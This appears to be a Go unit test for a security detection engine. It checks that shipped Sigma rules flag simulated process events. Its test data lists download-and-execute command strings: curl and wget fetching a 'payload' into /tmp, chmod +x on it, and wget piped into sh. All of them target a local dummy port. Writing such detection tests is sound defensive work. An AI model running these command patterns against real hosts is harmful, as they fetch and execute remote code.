package detect

import (
	"path/filepath"
	"testing"

	"embra/internal/event"
)

func TestSimulationCommandsMatchShippedSigmaRules(t *testing.T) {
	rules, filters, err := LoadDir(filepath.Join("..", "..", "configs", "sigma"))
	if err != nil {
		t.Fatalf("Sigma kuralları yüklenemedi: %v", err)
	}
	eng := NewEngine(rules, filters)

	tests := []struct {
		name, binary, command, ruleID string
	}{
		{
			name:    "curl download execute",
			binary:  "/usr/bin/sh",
			command: "sh -c /usr/bin/curl --max-time 1 http://127.0.0.1:9/payload -o /tmp/embra-sim/curl-payload; sh -c true",
			ruleID:  "a2d9e2f3-0f43-4c7a-bcd9-9acfc0d723aa",
		},
		{
			name:    "chmod tmp",
			binary:  "/usr/bin/chmod",
			command: "/usr/bin/chmod +x /tmp/embra-sim/payload.sh",
			ruleID:  "6419afd1-3742-47a5-a7e6-b50386cd15f8",
		},
		{
			name:    "wget tmp",
			binary:  "/usr/bin/wget",
			command: "/usr/bin/wget -q -T 1 -O /tmp/embra-sim/wget-payload http://127.0.0.1:9/payload",
			ruleID:  "cf610c15-ed71-46e1-bdf8-2bd1a99de6c4",
		},
		{
			name:    "pipe to shell",
			binary:  "/usr/bin/bash",
			command: "bash -c /usr/bin/wget -q -T 1 -O /tmp/embra-sim/wget-payload http://127.0.0.1:9/payload | sh & sleep 2 & wait",
			ruleID:  "880973f3-9708-491c-a77b-2a35a1921158",
		},
		{
			name:    "pipe to shell absolute argv zero",
			binary:  "/usr/bin/bash",
			command: "/usr/bin/bash -c /usr/bin/wget -qO- http://127.0.0.1:9/payload | sh & sleep 2 & wait",
			ruleID:  "880973f3-9708-491c-a77b-2a35a1921158",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := event.New(event.SourceEmbra, event.TypeProcessExec)
			ev.Binary = tt.binary
			ev.Comm = filepath.Base(tt.binary)
			ev.Message = tt.command
			findings := eng.Eval(ev)
			for _, f := range findings {
				if f.RuleID == tt.ruleID {
					return
				}
			}
			t.Fatalf("beklenen kural eşleşmedi: %s; findings=%+v", tt.ruleID, findings)
		})
	}
}
